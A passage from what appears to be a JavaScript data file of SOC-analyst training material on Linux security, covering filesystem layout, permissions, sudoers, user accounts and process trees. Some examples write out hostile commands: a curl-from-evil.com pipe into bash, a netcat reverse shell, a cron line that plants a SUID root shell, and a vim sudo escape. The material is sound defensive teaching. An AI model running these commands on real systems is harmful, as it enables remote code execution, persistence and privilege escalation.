      whyItMatters: "Every SOC investigation eventually touches a Linux system. File permissions, process trees, log files, network connections — these aren't optional skills. They're survival skills.",
      frameworks: [
        { name: "CIS Controls", reference: "Control 4 — Secure Configuration" },
        { name: "NIST CSF", reference: "ID.AM — Asset Management" }
      ],
      domainIntegration: {
        soc: "Linux servers generate the majority of logs in your SIEM",
        grc: "CIS Linux Benchmarks define compliance requirements",
        iam: "Linux user/group model is the foundation of server access control",
        dataSecurity: "Databases on Linux hold the crown jewels"
      },
      operationalContext: {
        shiftRelevance: "Most alerts you investigate will involve a Linux system",
        analystAction: "SSH → Navigate → Analyze logs → Identify threat → Contain",
        escalationTrigger: "Compromised Linux server = immediate L2 escalation"
      }
    },
    {
      topic: "Linux distributions in security (Ubuntu, CentOS, Kali)",
      definition: "Different Linux distributions serve different roles in enterprise environments. Ubuntu and CentOS/RHEL dominate production servers, while Kali Linux is the standard for penetration testing. As a SOC analyst, you need to know which distro is running because log locations, package managers, and security tools differ.",
      keyPoints: [
        "Ubuntu/Debian: /var/log/auth.log for authentication events",
        "RHEL/CentOS: /var/log/secure for authentication events",
        "Kali: Penetration testing — if you see it on a production network, investigate immediately",
        "Alpine: Container-optimized, minimal attack surface",
        "Package managers: apt (Debian), yum/dnf (RHEL), apk (Alpine)"
      ],
      realWorldExample: "Alert shows SSH brute force on a server. You need to check auth logs. Is it Ubuntu (/var/log/auth.log) or CentOS (/var/log/secure)? Wrong file = wasted investigation time. Know your distro.",
      whyItMatters: "Log file locations, service management, and security tool availability differ across distributions. Knowing the distro means knowing where to look.",
      frameworks: [
        { name: "CIS Benchmarks", reference: "Distribution-specific benchmarks (Ubuntu, RHEL)" }
      ],
      operationalContext: {
        shiftRelevance: "First step in any Linux investigation: identify the distribution",
        analystAction: "cat /etc/os-release → identify distro → use correct log paths",
        escalationTrigger: "Kali Linux detected on production network = unauthorized pentesting or attacker tool"
      }
    },
    {
      topic: "Filesystem hierarchy from a security perspective",
      definition: "The Linux filesystem hierarchy is standardized (FHS). Every directory has a defined purpose, and as a SOC analyst, specific directories are your investigation targets: /etc for configuration, /var/log for evidence, /tmp for attacker staging, /proc for live process data, and /home for user artifacts.",
      keyPoints: [
        "/etc — All system configurations: passwords, services, network, cron",
        "/var/log — Logs: authentication, system, application, kernel",
        "/tmp — World-writable: attackers stage payloads, tools, exfil here",
        "/proc — Virtual filesystem: live process info, memory maps, network state",
        "/home — User files: bash history, SSH keys, downloaded artifacts",
        "/root — Root home: highest privilege user artifacts",
        "/usr/bin, /usr/sbin — System binaries: check for trojaned replacements"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'Security-Critical Directory Map',
        items: [
          '┌─────────────────────────────────────────────────────────────┐',
          '│  DIRECTORY      │ SECURITY RELEVANCE       │ INVESTIGATE   │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  /etc/passwd     │ User accounts            │ UID 0 check   │',
          '│  /etc/shadow     │ Password hashes          │ Access audit   │',
          '│  /etc/sudoers    │ Privilege config         │ Misconfig hunt │',
          '│  /var/log/       │ ALL evidence             │ Always first   │',
          '│  /tmp/           │ Attacker staging         │ Hidden files   │',
          '│  /proc/          │ Live process data        │ Memory/net     │',
          '│  ~/.bash_history │ Command history          │ Attacker cmds  │',
          '│  ~/.ssh/         │ SSH keys                 │ Stolen keys    │',
          '│  /etc/cron.d/    │ Scheduled tasks          │ Persistence    │',
          '└─────────────────────────────────────────────────────────────┘'
        ]
      },
      realWorldExample: "Incident response on web server. Step 1: /var/log/auth.log (who logged in?). Step 2: /tmp and /dev/shm (attacker tools?). Step 3: /etc/cron.d (persistence?). Step 4: ~/.bash_history (what commands did they run?). Systematic directory knowledge = fast investigation.",
      whyItMatters: "Attackers follow predictable patterns on Linux. They download tools to /tmp, hide persistence in cron, and their footprints are in logs. Knowing where to look is the difference between catching them in minutes versus hours.",
      frameworks: [
        { name: "MITRE ATT&CK", reference: "T1083 — File and Directory Discovery" },
        { name: "CIS Controls", reference: "Control 3 — Data Protection" }
      ],
      domainIntegration: {
        soc: "/var/log feeds directly into SIEM — know the source files",
        iam: "/etc/passwd and /etc/shadow define local identity",
        dataSecurity: "Sensitive data locations must be mapped and monitored"
      },
      operationalContext: {
        shiftRelevance: "Every Linux investigation starts with knowing which directories to check",
        analystAction: "Identify target directories → Check logs → Search temp dirs → Review user artifacts",
        escalationTrigger: "Attacker tools found in /tmp or persistence in cron = confirmed compromise"
      }
    },
    {
      topic: "Shell navigation and essential commands",
      definition: "The Linux shell is your primary investigation interface. Mastering navigation commands (cd, ls, pwd), file inspection (cat, head, tail, less), and search tools (grep, find) is non-negotiable. These are the tools you'll use every single shift to investigate alerts.",
      keyPoints: [
        "ls -la: Show all files including hidden, with permissions and ownership",
        "cat, head, tail: View file contents (tail -f for live log monitoring)",
        "grep: Search for patterns in files — your primary log analysis tool",
        "find: Locate files by name, permission, owner, or modification time",
        "pipe (|): Chain commands for powerful analysis workflows",
        "wc -l: Count lines — essential for quantifying events"
      ],
      realWorldExample: "Alert: brute force on SSH. Your workflow: tail -100 /var/log/auth.log | grep 'Failed password' | wc -l → 847 failures. grep 'Accepted' /var/log/auth.log | grep '185.220.101.45' → one success. Brute force confirmed as successful compromise. Total time: 30 seconds.",
      whyItMatters: "Speed matters in incident response. The analyst who can grep through 50,000 log lines in seconds catches the attacker. The one opening files in a text editor loses critical time.",
      operationalContext: {
        shiftRelevance: "You will use grep, find, and tail on every shift involving a Linux system",
        analystAction: "grep 'pattern' logfile | sort | uniq -c | sort -rn → instant event analysis",
        escalationTrigger: "If you can't parse the logs quickly, escalate and request assistance"
      }
    },
    {
      topic: "Understanding stdin, stdout, stderr in log analysis",
      definition: "Linux processes communicate through three standard streams: stdin (input), stdout (output), and stderr (errors). Understanding streams lets you redirect output to files, chain commands with pipes, and filter errors from results — all essential for log analysis at scale.",
      keyPoints: [
        "stdin (0): Input stream — feeding data to commands",
        "stdout (1): Standard output — normal command results",
        "stderr (2): Error output — error messages separated from results",
        "Pipe (|): Connect stdout of one command to stdin of another",
        "Redirect (>): Save output to file; (>>) append to file",
        "2>/dev/null: Suppress errors for cleaner output"
      ],
      realWorldExample: "Scanning for SUID binaries: find / -perm -4000 2>/dev/null — the 2>/dev/null suppresses 'Permission denied' errors so you only see actual results. Without it, hundreds of error lines drown the important findings.",
      whyItMatters: "Log analysis at enterprise scale requires chaining commands efficiently. Pipes and redirects let you process millions of log lines without manual inspection."
    },
    {
      topic: "Man pages and command documentation",
      definition: "Every Linux command has a manual page (man page) documenting its options, syntax, and behavior. In a security investigation, you may encounter unfamiliar commands in bash history or cron jobs. Man pages tell you exactly what that command does — critical for understanding attacker actions.",
      keyPoints: [
        "man <command>: Full documentation for any command",
        "command --help: Quick option reference",
        "which <command>: Find where a binary lives",
        "type <command>: Check if it's built-in, alias, or external",
        "Attacker commands in bash_history → man page reveals intent"
      ],
      realWorldExample: "Bash history shows: 'curl -s http://evil.com/payload | base64 -d | bash'. Use man curl, man base64 to understand: silently download, decode base64, execute. This is a classic fileless payload delivery chain.",
      whyItMatters: "During incident response, you'll encounter commands you've never seen. Man pages are your instant reference — faster and more reliable than searching the internet."
    },
    {
      topic: "Security-relevant directories: /etc, /var/log, /tmp, /proc",
      definition: "Four directories contain 90% of what you need during a Linux security investigation. /etc holds configuration that defines the system's identity and access controls. /var/log holds evidence of everything that happened. /tmp is where attackers stage tools. /proc shows what's running right now.",
      keyPoints: [
        "/etc/passwd: Every user account on the system",
        "/etc/shadow: Password hashes (should be root-readable only)",
        "/etc/sudoers: Who can run what as root",
        "/var/log/auth.log: Every login attempt, sudo usage",
        "/tmp: World-writable — check for hidden files (ls -la /tmp)",
        "/proc/[PID]/: Live info about any running process"
      ],
      visualExample: {
        type: 'flow',
        title: 'Investigation Flow: Security Directories',
        items: [
          'Alert Received → SSH to Server',
          '↓ Step 1: /var/log/auth.log → WHO logged in?',
          '↓ Step 2: /tmp, /dev/shm → Attacker TOOLS staged?',
          '↓ Step 3: /etc/cron.d, /etc/sudoers → PERSISTENCE planted?',
          '↓ Step 4: /proc/[PID]/ → What is RUNNING now?',
          '↓ Step 5: ~/.bash_history → What COMMANDS were run?',
          '→ Evidence collected → Document → Escalate'
        ]
      },
      realWorldExample: "Server compromise investigation:\n1. /var/log/auth.log shows login from Tor exit node at 03:00\n2. /tmp/.hidden/ contains reverse shell binary\n3. /etc/cron.d/update-check has attacker persistence job\n4. /proc shows active C2 connection\nTotal investigation: 5 minutes using directory knowledge.",
      whyItMatters: "Memorize these four directories. They're your investigation checklist for every Linux incident. Forget one, and you miss evidence.",
      frameworks: [
        { name: "MITRE ATT&CK", reference: "T1083 (File Discovery), T1053 (Scheduled Task)" }
      ],
      operationalContext: {
        shiftRelevance: "These directories are checked on EVERY Linux investigation",
        analystAction: "Systematic sweep: logs → temp → config → processes → user artifacts",
        escalationTrigger: "Evidence of compromise in any of these directories = escalate with findings"
      }
    }
  ],

  502: [
    {
      topic: "Unix permission model: read, write, execute",
      definition: "Every file and directory on Linux has three permission types (read/write/execute) applied to three identity levels (owner/group/others). This 9-bit permission model is the fundamental access control mechanism. A single misconfigured bit can grant an attacker root access.",
      keyPoints: [
        "Read (r/4): View file contents or list directory entries",
        "Write (w/2): Modify file or create/delete files in directory",
        "Execute (x/1): Run file as program or enter directory",
        "Permission string: -rwxr-xr-x (type + owner + group + others)",
        "Octal notation: 755 = rwxr-xr-x, 644 = rw-r--r--, 600 = rw-------"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'Permission String Anatomy',
        items: [
          '┌─────────────────────────────────────────────────────────────┐',
          '│  -rwxr-xr-x  1  root  root  68208  /usr/bin/passwd        │',
          '│  │├─┤├─┤├─┤                                                │',
          '│  │ │   │   │                                                │',
          '│  │ │   │   └─ Others: r-x (read + execute)                 │',
          '│  │ │   └───── Group:  r-x (read + execute)                 │',
          '│  │ └───────── Owner:  rwx (full access)                    │',
          '│  └─────────── Type:   - (regular file)                     │',
          '│                                                             │',
          '│  DANGEROUS PERMISSIONS:                                     │',
          '│  -rw-rw-rw- (666) = World-writable file                    │',
          '│  drwxrwxrwx (777) = World-writable directory               │',
          '│  -rwsr-xr-x       = SUID bit set (runs as owner)          │',
          '└─────────────────────────────────────────────────────────────┘'
        ]
      },
      realWorldExample: "Audit reveals /etc/shadow has permissions -rw-r--r-- (644). Problem: 'others' can READ password hashes. Correct permission: -rw-r----- (640). This single misconfiguration enables offline password cracking for any local user.",
      whyItMatters: "Permission misconfigurations are the #1 finding in Linux security audits and one of the easiest paths to privilege escalation.",
      frameworks: [
        { name: "CIS Benchmark", reference: "6.1 — System File Permissions" },
        { name: "MITRE ATT&CK", reference: "T1222 — File and Directory Permissions Modification" }
      ],
      domainIntegration: {
        soc: "Permission changes on critical files generate SIEM alerts",
        grc: "CIS benchmarks mandate specific permissions for system files",
        iam: "Permissions enforce the principle of least privilege at file level",
        dataSecurity: "Sensitive files must have restrictive permissions"
      },
      operationalContext: {
        shiftRelevance: "Permission audits are part of hardening and post-incident review",
        analystAction: "ls -la → check permissions → compare against CIS baseline → remediate",
        escalationTrigger: "World-readable /etc/shadow or unauthorized SUID binaries = critical finding"
      }
    },
    {
      topic: "Owner, group, others — identity-based access",
      definition: "Linux maps every file to an owner (user) and a group, then applies separate permissions for owner, group members, and everyone else. This identity-based model means that who you are determines what you can access — the foundation of access control on Linux.",
      keyPoints: [
        "Every file has exactly one owner and one group",
        "chown changes ownership, chgrp changes group",
        "New files inherit the creating user as owner",
        "Group membership enables team-based access control",
        "Service accounts should own only their required files"
      ],
      realWorldExample: "Web application files owned by www-data:www-data with permissions 640. Only the web server process can read them. If an attacker compromises a different service account, they can't access the web app's configuration or database credentials.",
      whyItMatters: "Proper ownership prevents lateral access. If every file is owned by root with world-readable permissions, compromising any account exposes everything."
    },
    {
      topic: "Numeric (octal) vs symbolic permissions",
      definition: "Permissions can be expressed in symbolic notation (rwxr-xr-x) or octal notation (755). SOC analysts must read both fluently — ls output uses symbolic, and chmod commands often use octal. Speed in reading permissions directly impacts investigation efficiency.",
      keyPoints: [
        "Octal: r=4, w=2, x=1 — add values per group",
        "755 = rwxr-xr-x (owner full, group/others read+execute)",
        "644 = rw-r--r-- (owner read/write, group/others read-only)",
        "600 = rw------- (owner only — used for SSH keys, shadow)",
        "777 = rwxrwxrwx (DANGEROUS — everyone has full access)"
      ],
      realWorldExample: "During incident review, you see: chmod 777 /etc/cron.d/backup in bash_history. Instant recognition: the attacker made a root cron job world-writable to inject persistence. This is why fluency in octal matters.",
      whyItMatters: "Attackers modify permissions to enable exploitation. If you can't instantly translate 777 or 4755, you'll miss critical indicators."
    },
    {
      topic: "SUID, SGID, sticky bit — security implications",
      definition: "Special permission bits change execution behavior. SUID (Set User ID) runs a program as the file owner (often root) regardless of who executes it. SGID does the same for group. These are powerful and dangerous — attackers abuse SUID binaries for instant privilege escalation.",
      keyPoints: [
        "SUID (4xxx): Execute as file owner — 's' in owner execute position",
        "SGID (2xxx): Execute as file group — 's' in group execute position",
        "Sticky bit (1xxx): Only owner can delete files in directory — 't' in others execute",
        "Legitimate SUID: /usr/bin/passwd, /usr/bin/sudo",
        "Malicious SUID: Any binary in /tmp, /dev/shm, or hidden directories"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'SUID Binary Audit Results',
        items: [
          '┌─────────────────────────────────────────────────────────────┐',
          '│  SUID BINARY SCAN RESULTS                                  │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  ✅ /usr/bin/passwd     (expected — password changes)      │',
          '│  ✅ /usr/bin/sudo       (expected — privilege elevation)   │',
          '│  ✅ /usr/bin/su         (expected — switch user)           │',
          '│  ✅ /usr/bin/newgrp     (expected — group changes)        │',
          '│  🔴 /tmp/.cache/nmap    (SUSPICIOUS — tool in /tmp)       │',
          '│  🔴 /var/tmp/.x/shell  (CRITICAL — hidden SUID shell)    │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  Expected: 12 | Found: 14 | ANOMALIES: 2                  │',
          '└─────────────────────────────────────────────────────────────┘'
        ]
      },
      realWorldExample: "find / -perm -4000 -type f 2>/dev/null reveals /var/tmp/.x/shell with SUID root. Any user who runs this gets an instant root shell. This is a textbook attacker backdoor — remove immediately and investigate how it was placed.",
      whyItMatters: "SUID abuse is one of the most common Linux privilege escalation techniques. Regular SUID audits catch backdoors that other tools miss.",
      frameworks: [
        { name: "MITRE ATT&CK", reference: "T1548.001 — Abuse Elevation Control Mechanism: SUID/SGID" },
        { name: "CIS Benchmark", reference: "6.1.13 — Audit SUID Executables" }
      ],
      operationalContext: {
        shiftRelevance: "SUID audits are part of hardening verification and post-compromise review",
        analystAction: "find / -perm -4000 → compare against known-good baseline → investigate anomalies",
        escalationTrigger: "Unknown SUID binary in /tmp or hidden directory = confirmed backdoor"
      }
    },
    {
      topic: "Dangerous permissions: world-writable, SUID root binaries",
      definition: "World-writable files (permission x2 in 'others' position) and SUID root binaries are the two most dangerous permission configurations on Linux. World-writable files let anyone modify system files. SUID root binaries let anyone execute as root. Together, they represent the majority of Linux privilege escalation paths.",
      keyPoints: [
        "World-writable system files = anyone can modify configuration/scripts",
        "World-writable cron jobs owned by root = instant privilege escalation",
        "SUID root binaries with shell escapes (vim, find, nmap) = root shell",
        "GTFOBins: Database of UNIX binaries exploitable for escalation",
        "Automated scanning: find / -perm -o+w and find / -perm -4000"
      ],
      realWorldExample: "Compliance scan finds /etc/cron.d/cleanup is world-writable (666) and runs as root. Any user can edit this file to add: '* * * * * /bin/bash -c \"cp /bin/bash /tmp/rootshell && chmod 4755 /tmp/rootshell\"' — creating a SUID root shell in 60 seconds.",
      whyItMatters: "These two misconfigurations appear in nearly every Linux penetration test. Knowing how to find and fix them prevents the most common attacks."
    },
    {
      topic: "Finding permission misconfigurations with find command",
      definition: "The find command with permission flags (-perm) is your primary tool for auditing file permissions at scale. It can locate SUID binaries, world-writable files, files with no owner, and recently modified system files — all indicators of compromise or misconfiguration.",
      keyPoints: [
        "find / -perm -4000: All SUID binaries",
        "find / -perm -2000: All SGID binaries",
        "find / -perm -o+w -type f: World-writable files",
        "find / -nouser -o -nogroup: Orphaned files (deleted accounts)",
        "find /etc -mtime -1: Config files modified in last 24 hours",
        "Always append 2>/dev/null to suppress permission errors"
      ],
      realWorldExample: "Post-incident audit: find / -mtime -2 -perm -4000 2>/dev/null reveals a new SUID binary created 1 day ago. Cross-reference with auth.log shows it was created 3 minutes after the attacker gained root. Confirmed persistence mechanism.",
      whyItMatters: "Manual file-by-file inspection is impossible at scale. The find command audits thousands of files in seconds — essential for both proactive hardening and post-incident forensics.",
      frameworks: [
        { name: "CIS Benchmark", reference: "6.1 — System File Permissions (automated scanning)" }
      ]
    },
    {
      topic: "ACLs and extended attributes for fine-grained control",
      definition: "Standard Unix permissions offer three levels (owner/group/others). Access Control Lists (ACLs) extend this to grant specific permissions to individual users or groups beyond the basic three. Extended attributes (xattr) store additional metadata like security labels used by SELinux and AppArmor.",
      keyPoints: [
        "getfacl: View ACLs on a file",
        "setfacl -m u:analyst:rx file: Grant specific user access",
        "ACLs shown as '+' in ls -la output",
        "SELinux labels stored as extended attributes",
        "ACLs override standard permissions — can create hidden access"
      ],
      realWorldExample: "Investigation reveals a file has standard permissions 600 (owner only) but getfacl shows an ACL granting read access to user 'backup'. This hidden access could be an attacker's data exfiltration path that standard permission checks miss.",
      whyItMatters: "ACLs can grant access that isn't visible in standard ls -la output. If you only check basic permissions, you miss ACL-based access — a blind spot attackers exploit."
    }
  ],

  503: [
    {
      topic: "User accounts: /etc/passwd, /etc/shadow anatomy",
      definition: "Every Linux user account is defined in /etc/passwd (account metadata) and /etc/shadow (password hashes). Understanding these files lets you enumerate users, identify service accounts, detect backdoor accounts, and find password policy violations.",
      keyPoints: [
        "/etc/passwd format: username:x:UID:GID:comment:home:shell",
        "UID 0 = root privileges — ANY account with UID 0 is root-equivalent",
        "/etc/shadow format: username:hash:lastchange:min:max:warn:inactive:expire",
        "Password hash types: $1$ (MD5), $5$ (SHA-256), $6$ (SHA-512), $y$ (yescrypt)",
        "Accounts with /bin/bash can login interactively; /usr/sbin/nologin cannot"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'User Account Security Audit',
        items: [
          '┌─────────────────────────────────────────────────────────────┐',
          '│  /etc/passwd ANALYSIS                                      │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  root:x:0:0:root:/root:/bin/bash          ✅ Expected     │',
          '│  www-data:x:33:33::/var/www:/usr/sbin/nologin  ✅ Service │',
          '│  admin:x:1000:1000::/home/admin:/bin/bash  ✅ Normal      │',
          '│  backdoor:x:0:0::/root:/bin/bash           🔴 UID 0!     │',
          '│  test:x:1001:1001::/tmp:/bin/bash          🟡 /tmp home  │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  FINDINGS: 1 unauthorized UID 0, 1 suspicious home dir    │',
          '└─────────────────────────────────────────────────────────────┘'
        ]
      },
      realWorldExample: "Incident response reveals: grep ':0:' /etc/passwd returns two entries. One is 'root', the other is 'sysadmin'. A second UID 0 account is almost always an attacker-created backdoor for persistent root access.",
      whyItMatters: "User account enumeration is step 1 in any Linux investigation. Backdoor accounts with UID 0 are the most common persistence mechanism — and the easiest to detect if you know what to look for.",
      frameworks: [
        { name: "MITRE ATT&CK", reference: "T1136.001 — Create Account: Local Account" },
        { name: "CIS Benchmark", reference: "6.2 — User and Group Settings" }
      ],
      operationalContext: {
        shiftRelevance: "Check /etc/passwd during every compromise investigation",
        analystAction: "grep ':0:' /etc/passwd → verify only root has UID 0 → check for new accounts",
        escalationTrigger: "Unknown UID 0 account = confirmed backdoor, escalate immediately"
      }
    },
    {
      topic: "Group management and membership",
      definition: "Linux groups enable team-based access control. Users can belong to multiple groups, and group membership determines access to shared files and resources. From a security perspective, group membership is a privilege — especially membership in sudo, docker, or adm groups.",
      keyPoints: [
        "/etc/group: Defines all groups and their members",
        "Primary group: Set in /etc/passwd (GID field)",
        "Supplementary groups: Additional access via /etc/group",
        "Privileged groups: sudo, wheel, docker, adm, shadow",
        "Docker group = root-equivalent (container escape to host)"
      ],
      realWorldExample: "User 'webdev' is in the 'docker' group. Docker group members can mount the host filesystem into containers, effectively gaining root access. This is root-equivalent access disguised as a development convenience.",
      whyItMatters: "Group membership is often overlooked in security reviews but can provide hidden privilege escalation paths, especially through groups like docker, lxd, and disk."
    },
    {
      topic: "Root access: su vs sudo — security trade-offs",
      definition: "su switches to another user's identity entirely (requires their password). sudo executes a single command as another user (requires your own password, configured in sudoers). Modern security practice strongly favors sudo: it provides granular control, logging, and accountability that su cannot.",
      keyPoints: [
        "su: Switch user — requires target user's password, no audit trail of commands",
        "sudo: Run as another user — uses your password, full command logging",
        "su -: Full login shell (inherits root's environment)",
        "sudo -i: Interactive root shell via sudo (logged, auditable)",
        "Security preference: sudo > su (accountability, granularity, logging)"
      ],
      realWorldExample: "Two admins share the root password for su. An unauthorized change is made. Who did it? Unknown — su provides no accountability. With sudo, every command is logged with the executing user's identity. Audit trail intact.",
      whyItMatters: "sudo provides the audit trail that SOC analysts depend on. Every sudo command appears in auth.log with the executing user, command, and timestamp. su just shows 'session opened for user root' — useless for attribution."
    },
    {
      topic: "Sudoers file: configuration and misconfigurations",
      definition: "The /etc/sudoers file controls who can run what commands as which users. It's the most security-critical configuration file on Linux. A single misplaced NOPASSWD or a dangerous command allowance can give any user instant root access.",
      keyPoints: [
        "Syntax: user HOST=(RUNAS) COMMANDS",
        "NOPASSWD: Allows execution without password verification",
        "ALL=(ALL) NOPASSWD: ALL — full root access without password",
        "Dangerous commands: vim, less, find, python, bash, nmap",
        "GTFOBins: Database of binaries exploitable via sudo"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'Sudoers Audit — Risk Assessment',
        items: [
          '┌─────────────────────────────────────────────────────────────┐',
          '│  SUDOERS AUDIT RESULTS                                     │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  ✅ root ALL=(ALL:ALL) ALL              Standard           │',
          '│  ✅ %admin ALL=(ALL) ALL                Group admin        │',
          '│  🟡 deploy ALL=(ALL) NOPASSWD: /usr/bin/systemctl         │',
          '│     Risk: systemctl can manage any service                 │',
          '│  🔴 webuser ALL=(ALL) NOPASSWD: /usr/bin/vim              │',
          '│     CRITICAL: vim has shell escape (:!bash = root shell)  │',
          '│  🔴 backup ALL=(ALL) NOPASSWD: /usr/bin/python3           │',
          '│     CRITICAL: python can spawn root shell directly        │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  CRITICAL FINDINGS: 2 | Total entries: 5                  │',
          '└─────────────────────────────────────────────────────────────┘'
        ]
      },
      realWorldExample: "Pentester finds: webuser ALL=(ALL) NOPASSWD: /usr/bin/vim. Exploitation: sudo vim → type :!bash → root shell in 3 seconds. No password needed. The sysadmin thought 'just vim, what could go wrong?' — everything.",
      whyItMatters: "Sudo misconfiguration is the #1 Linux privilege escalation vector in real-world pentests. Every SOC analyst must be able to audit sudoers and identify dangerous entries.",
      frameworks: [
        { name: "MITRE ATT&CK", reference: "T1548.003 — Abuse Elevation Control Mechanism: Sudo" },
        { name: "CIS Benchmark", reference: "5.3 — Configure sudo" }
      ]
    },
    {
      topic: "Privilege escalation techniques attackers use",
      definition: "Privilege escalation is the attacker's path from initial low-privilege access to root. Common techniques include: SUID binary abuse, sudo misconfiguration exploitation, kernel exploits, credential harvesting, and cron job manipulation. Every technique leaves detectable evidence.",
      keyPoints: [
        "Sudo abuse: NOPASSWD on dangerous binaries (vim, find, python)",
        "SUID exploitation: Abusing SUID binaries or planting new ones",
        "Kernel exploits: DirtyPipe, DirtyCow (require outdated kernel)",
        "Cron manipulation: World-writable cron jobs running as root",
        "Credential harvesting: Reading /etc/shadow, SSH keys, config files",
        "Path hijacking: Manipulating PATH to execute malicious binaries"
      ],
      realWorldExample: "Attack chain: 1) Gain access as www-data via web exploit, 2) find / -perm -4000 reveals custom SUID binary, 3) Binary has buffer overflow, 4) Exploit → root shell, 5) Create UID 0 backdoor account. Total time: 4 minutes.",
      whyItMatters: "Understanding escalation techniques means understanding what evidence to look for. Each technique leaves specific artifacts in logs, filesystem, and process state.",
      frameworks: [
        { name: "MITRE ATT&CK", reference: "TA0004 — Privilege Escalation (multiple techniques)" }
      ]
    },
    {
      topic: "Detecting unauthorized privilege changes",
      definition: "Privilege changes leave evidence in auth.log (sudo usage, su sessions), /etc/passwd (new accounts), /etc/group (group membership changes), and audit logs (if auditd is configured). SOC analysts must monitor these indicators continuously.",
      keyPoints: [
        "auth.log: sudo commands, su sessions, failed su/sudo attempts",
        "New UID 0 accounts in /etc/passwd",
        "Additions to sudo/wheel/docker groups",
        "SUID bit changes on system binaries",
        "Auditd: syscall monitoring for privilege-related operations"
      ],
      realWorldExample: "SIEM alert: 'New user added to sudo group.' Investigation: auth.log shows user 'webadmin' used sudo to run 'usermod -aG sudo compromised_account'. Cross-reference: webadmin's session was initiated from a known-malicious IP. Attacker is building persistent privileged access.",
      whyItMatters: "Privilege escalation is the step between 'attacker has access' and 'attacker has control.' Detecting it in progress can prevent full compromise."
    },
    {
      topic: "Service accounts and their security implications",
      definition: "Service accounts run system services (web servers, databases, cron jobs). They should have minimal privileges, no interactive shell, and restricted filesystem access. Compromised service accounts are attackers' primary foothold on Linux systems.",
      keyPoints: [
        "Service accounts should have /usr/sbin/nologin as shell",
        "Should own only their required files and directories",
        "Should NOT be in privileged groups (sudo, docker)",
        "Common service accounts: www-data, mysql, postgres, nobody",
        "Compromise of service account = access to service's data and configuration"
      ],
      realWorldExample: "Web application vulnerability gives attacker a shell as www-data. This service account can read the application's database credentials in config files. Attacker now has database access — all because the service account had read access to connection strings.",
      whyItMatters: "Service accounts are the most common initial access point. Their privilege level determines how far an attacker can go without escalation."
    }
  ],

  504: [
    {
      topic: "Process fundamentals: PID, PPID, process trees",
      definition: "Every running program is a process with a unique Process ID (PID) and a Parent Process ID (PPID). Process trees show parent-child relationships — critical for detecting malicious process chains. Legitimate processes have expected parents; malicious ones often have suspicious lineage.",
      keyPoints: [
        "PID: Unique identifier for each running process",
        "PPID: Parent process — who spawned this process",
        "Process tree: Visual hierarchy of process relationships",
        "Init/systemd (PID 1): Parent of all processes",
        "Orphan processes: Parent died, adopted by PID 1 — investigate"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'Process Tree — Suspicious vs Normal',
        items: [
          '┌─────────────────────────────────────────────────────────────┐',
          '│  NORMAL Process Tree:                                      │',
          '│  systemd(1) → sshd(850) → sshd(4521) → bash(4522)        │',
          '│                                                             │',
          '│  SUSPICIOUS Process Tree:                                  │',
          '│  apache2(1200) → sh(4800) → python3(4801) → nc(4802)     │',
          '│                                                             │',
          '│  ⚠️ WHY SUSPICIOUS:                                        │',
          '│  • Web server spawning shell = command injection           │',
          '│  • Shell spawning python = payload execution               │',
          '│  • Python spawning netcat = reverse shell / C2             │',
          '└─────────────────────────────────────────────────────────────┘'
        ]
      },
      realWorldExample: "ps auxf shows: apache2 → sh → python3 → nc -e /bin/bash 185.x.x.x 4444. This is a web shell exploitation chain: web server was exploited, spawned a shell, which launched a reverse shell. The process tree tells the complete attack story.",
      whyItMatters: "Process trees are your X-ray into system behavior. A web server shouldn't spawn shells. A database shouldn't run wget. Abnormal parent-child relationships are your strongest detection signal.",
      frameworks: [
        { name: "MITRE ATT&CK", reference: "T1059 — Command and Scripting Interpreter" }
      ],
      operationalContext: {
        shiftRelevance: "Process analysis is part of every host-based investigation",
        analystAction: "ps auxf → identify suspicious parent-child chains → correlate with logs",
        escalationTrigger: "Web server or database spawning shells = confirmed exploitation"
      }
    },
    {
      topic: "Viewing processes: ps, top, htop for security analysis",
      definition: "Three essential commands for process visibility: ps (snapshot), top (real-time), htop (interactive). For security analysis, ps aux and ps auxf (with forest view) reveal process ownership, resource consumption, and parent-child relationships — all critical for identifying malicious activity.",
      keyPoints: [
        "ps aux: All processes with user, PID, CPU, memory, command",
        "ps auxf: Forest view showing parent-child tree structure",
        "top: Real-time sorted by CPU/memory — spot resource abuse",
        "Key columns: USER, PID, %CPU, %MEM, COMMAND",
        "Look for: unknown names, high CPU, hidden dirs, suspicious parents"
      ],
      realWorldExample: "top shows process 'kworker_update' consuming 99.8% CPU, running as www-data from /tmp/.cache/. Real kworker processes are kernel threads (shown in brackets [kworker/0:1]). This is a cryptominer disguised with a kernel-like name.",
      whyItMatters: "Process listing is your first action when investigating a Linux server. The ability to instantly spot anomalies in the process list separates effective analysts from ineffective ones."
    },
    {
      topic: "Service management: systemd, systemctl",
      definition: "systemd manages all system services on modern Linux. systemctl starts, stops, enables, and disables services. From a security perspective, understanding systemd means understanding what's configured to run on the system — and detecting when attackers add malicious services for persistence.",
      keyPoints: [
        "systemctl list-units --type=service: All running services",
        "systemctl status <service>: Detailed service information",
        "systemctl enable/disable: Control auto-start at boot",
        "Service files in /etc/systemd/system/ and /usr/lib/systemd/system/",
        "Attacker persistence: creating custom .service files"
      ],
      realWorldExample: "Incident investigation: find /etc/systemd/system -name '*.service' -mtime -7 reveals a new service file 'system-update.service' created 2 days ago. Contents: ExecStart=/tmp/.hidden/backdoor, Restart=always. Attacker created persistent backdoor disguised as a system update service.",
      whyItMatters: "Systemd services are a preferred persistence mechanism because they auto-restart on failure and survive reboots. Auditing services is essential for detecting backdoors."
    },
    {
      topic: "Identifying suspicious processes and orphans",
      definition: "Suspicious processes exhibit characteristics that deviate from normal system behavior: unusual binary locations (/tmp, /dev/shm), kernel-mimicking names, excessive resource consumption, connections to external IPs, and orphaned parent processes.",
      keyPoints: [
        "Location: Legitimate binaries live in /usr/bin, /usr/sbin — NOT /tmp",
        "Name mimicry: kworker, sshd, crond — attackers copy legitimate names",
